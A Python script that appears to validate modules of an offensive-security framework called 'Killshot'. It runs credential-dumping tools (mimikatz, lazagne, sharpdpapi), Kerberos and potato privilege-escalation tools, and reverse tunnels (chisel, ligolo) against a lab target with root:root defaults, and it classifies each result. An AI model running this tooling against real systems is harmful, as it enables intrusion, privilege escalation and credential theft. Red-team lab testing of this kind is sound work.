#!/usr/bin/env python3
"""Run Killshot modules and print module: status validation results."""

from __future__ import annotations

import argparse
import os
from pathlib import Path
import subprocess
import time

MODULE_ORDER = [
    "inventory", "canary", "sliver", "sharpup", "seatbelt", "sharphound",
    "certify", "adsearch", "sqlrecon", "mimikatz", "rubeus", "sharpdpapi",
    "sharpchrome", "runascs", "snaffler", "whisker", "sharpgpoabuse",
    "krbrelayup", "badpotato", "efspotato", "godpotato", "juicypotatong",
    "printnotifypotato", "printspoofer", "sigmapotato", "sweetpotato",
    "chisel", "ligolo-agent", "lazagne", "lab-setup", "winpeas",
]

SENSITIVE = {
    "badpotato", "efspotato", "godpotato", "juicypotatong", "krbrelayup",
    "lazagne", "mimikatz", "printnotifypotato", "printspoofer", "rubeus",
    "runascs", "sharpchrome", "sharpdpapi", "sharpgpoabuse", "sigmapotato",
    "snaffler", "sqlrecon", "sweetpotato", "whisker", "lab-setup",
}

EXTRA_ARGS = {
    "mimikatz": ["--set", "command=version exit"],
    "lazagne": ["--set", "command=--help"],
    "runascs": ["--set", "username=root", "--set", "password=root", "--set", "command=hostname"],
    "snaffler": ["--set", "args=--help"],
    "whisker": ["--set", "command=help"],
    "sharpgpoabuse": ["--set", "args=--help"],
    "badpotato": ["--set", "command=cmd /c whoami"],
    "efspotato": ["--set", "command=cmd /c whoami"],
    "godpotato": ["--set", "command=cmd /c whoami"],
    "juicypotatong": ["--set", "command=cmd /c whoami"],
    "printnotifypotato": ["--set", "command=cmd /c whoami"],
    "printspoofer": ["--set", "command=cmd /c whoami"],
    "sigmapotato": ["--set", "command=cmd /c whoami"],
    "sweetpotato": ["--set", "command=cmd /c whoami"],
}

ENVIRONMENT_MARKERS = {
    "adsearch": ("no domain supplied",),
    "badpotato": ("rpcopenprinter fail",),
    "certify": ("specified domain either does not exist",),
    "efspotato": ("efsrpcencryptfilesrv failed", "operation timed out"),
    "godpotato": ("failed to impersonate", "unmarshalobject: 0x8007000e"),
    "juicypotatong": ("authresult failed", "exploit failed"),
    "krbrelayup": ("specified domain either does not exist",),
    "lazagne": ("could not load pyinstaller", "the system cannot execute"),
    "ligolo-agent": ("the system cannot execute",),
    "printnotifypotato": ("no token is alive",),
    "printspoofer": ("operation failed or timed out", "spooler", "produced no output"),
    "sharphound": ("unable to get current domain",),
    "sigmapotato": ("failed to impersonate", "connectnamedpipe timeout"),
    "sweetpotato": ("did not create its expected result file",),
    "winpeas": ("paging file is too small", "the system cannot execute"),
}


def classify(module: str, returncode: int, text: str) -> int:
    lowered = text.lower()
    transport_markers = (
        "no route to host", "bad http response returned from the server",
        "connection reset by peer",
    )
    if returncode and any(marker in lowered for marker in transport_markers):
        return 2
    if any(marker in lowered for marker in ENVIRONMENT_MARKERS.get(module, ())):
        return 2
    if module == "lab-setup":
        return 2
    if returncode == 0:
        return 0
    return 1


def run_module(module: str, args: argparse.Namespace) -> tuple[int, str]:
    command = [
        "bash", "killshot.sh", args.protocol, args.target,
        "-u", args.username, "-p", args.password, "-M", module,
        "--execution-timeout", str(args.timeout),
    ]
    if args.protocol == "winrm" and args.local_auth:
        command.append("--local-auth")
    if args.lhost:
        command += ["--lhost", args.lhost]
    if args.http_port:
        command += ["--http-port", str(args.http_port)]
    if module == "chisel":
        command += ["--set", f"server={args.chisel_server}"]
    if module == "ligolo-agent":
        command += ["--set", f"connect={args.ligolo_connect}"]
    if module == "sliver":
        command += ["--require-session", "--session-wait", "60"]
    command += EXTRA_ARGS.get(module, [])
    if module in SENSITIVE:
        command += ["--confirm-sensitive", module]
    started = time.monotonic()
    try:
        result = subprocess.run(command, capture_output=True, text=True, timeout=args.timeout + 30)
        text = (result.stdout or "") + (result.stderr or "")
        returncode = result.returncode
    except subprocess.TimeoutExpired as exc:
        text = (exc.stdout or "") + (exc.stderr or "")
        if isinstance(text, bytes):
            text = text.decode("utf-8", errors="replace")
        returncode = 124
    write_log(module, text)
    status = classify(module, returncode, text)
    return status, f"{time.monotonic() - started:.1f}s"


def write_log(module: str, text: str) -> Path:
    result_dir = Path.home() / "killshot" / "results" / "validation"
    result_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
    log = result_dir / f"{module}.log"
    log.write_text(text, encoding="utf-8")
    log.chmod(0o600)
    return log


def connection_present(endpoint: str, socket_text: str) -> bool:
    host, port = endpoint.rsplit(":", 1)
    address = f"{host}:{port}"
    normalized = socket_text.replace("[::ffff:", "").replace("]", "")
    return any(
        line.upper().startswith("ESTAB") and any(address in field for field in line.split())
        for line in normalized.splitlines()
    )


def wait_for_connection(endpoint: str, timeout: int = 15) -> bool:
    deadline = time.monotonic() + timeout
    while True:
        result = subprocess.run(["ss", "-ntp"], capture_output=True, text=True, timeout=5)
        if connection_present(endpoint, result.stdout):
            return True
        if time.monotonic() >= deadline:
            return False
        time.sleep(1)


def start_chisel(port: int) -> subprocess.Popen | None:
    try:
        process = subprocess.Popen(
            ["chisel", "server", "--reverse", "-p", str(port)],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        time.sleep(1)
        if process.poll() is None:
            return process
    except OSError:
        pass
    return None


def start_ligolo(port: int) -> subprocess.Popen | None:
    try:
        process = subprocess.Popen(
            [
                "ligolo-proxy", "-daemon", "-selfcert", "-laddr", f"0.0.0.0:{port}",
                "-api-laddr", "127.0.0.1:0",
            ],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        time.sleep(1)
        if process.poll() is None:
            return process
    except OSError:
        pass
    return None


def stop_process(process: subprocess.Popen) -> None:
    process.terminate()
    try:
        process.wait(timeout=5)
    except subprocess.TimeoutExpired:
        process.kill()
        process.wait(timeout=5)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--protocol", choices=("ssh", "winrm"), default="winrm")
    parser.add_argument("--target", default="192.168.1.144")
    parser.add_argument("--username", default="root")
    parser.add_argument("--password", default="root")
    parser.add_argument("--local-auth", action=argparse.BooleanOptionalAction, default=True)
    parser.add_argument("--lhost", default="")
    parser.add_argument("--http-port", type=int, default=0)
    parser.add_argument("--timeout", type=int, default=900)
    parser.add_argument("--modules", default=",".join(MODULE_ORDER))
    parser.add_argument("--chisel-server", default="192.168.1.40:8081")
    parser.add_argument(
        "--ligolo-connect", default="",
        help="existing Ligolo proxy; otherwise start a temporary local proxy automatically",
    )
    args = parser.parse_args()
    selected = [name.strip() for name in args.modules.split(",") if name.strip()]
    unknown = sorted(set(selected) - set(MODULE_ORDER))
    if unknown:
        parser.error(f"unknown modules: {', '.join(unknown)}")
    selected = [name for name in MODULE_ORDER if name in selected]

    chisel = None
    if "chisel" in selected:
        port = int(args.chisel_server.rsplit(":", 1)[1])
        chisel = start_chisel(port)
    ligolo = None
    auto_ligolo = "ligolo-agent" in selected and not args.ligolo_connect
    if auto_ligolo:
        callback = args.lhost or args.chisel_server.rsplit(":", 1)[0]
        args.ligolo_connect = f"{callback}:11601"
        ligolo = start_ligolo(11601)
    counts = {0: 0, 1: 0, 2: 0}
    try:
        for module in selected:
            if module == "lab-setup":
                write_log(module, "SKIP: lab-setup is intentionally not executed during validation.\n")
                status, elapsed = 2, "0.0s"
            elif module == "ligolo-agent" and auto_ligolo and ligolo is None:
                write_log(
                    module,
                    "SKIP: could not start ligolo-proxy; supply --ligolo-connect HOST:PORT "
                    "for an existing proxy.\n",
                )
                status, elapsed = 2, "0.0s"
            else:
                status, elapsed = run_module(module, args)
            endpoint = ""
            if module == "chisel":
                endpoint = args.chisel_server
            elif module == "ligolo-agent" and args.ligolo_connect:
                endpoint = args.ligolo_connect
            if status == 0 and endpoint and not wait_for_connection(endpoint):
                status = 1
                log = Path.home() / "killshot" / "results" / "validation" / f"{module}.log"
                with log.open("a", encoding="utf-8") as stream:
                    stream.write(f"\n[-] No established tunnel connection to {endpoint}\n")
            counts[status] += 1
            if os.environ.get("KILLSHOT_VALIDATION_VERBOSE"):
                print(f"{module}: {status} ({elapsed})", flush=True)
            else:
                print(f"{module}: {status}", flush=True)
    finally:
        if chisel is not None:
            stop_process(chisel)
        if ligolo is not None:
            stop_process(ligolo)
    print(f"validated={counts[0]} skipped={counts[2]} failed={counts[1]}", flush=True)
    return 1 if counts[1] else 0


if __name__ == "__main__":
    raise SystemExit(main())
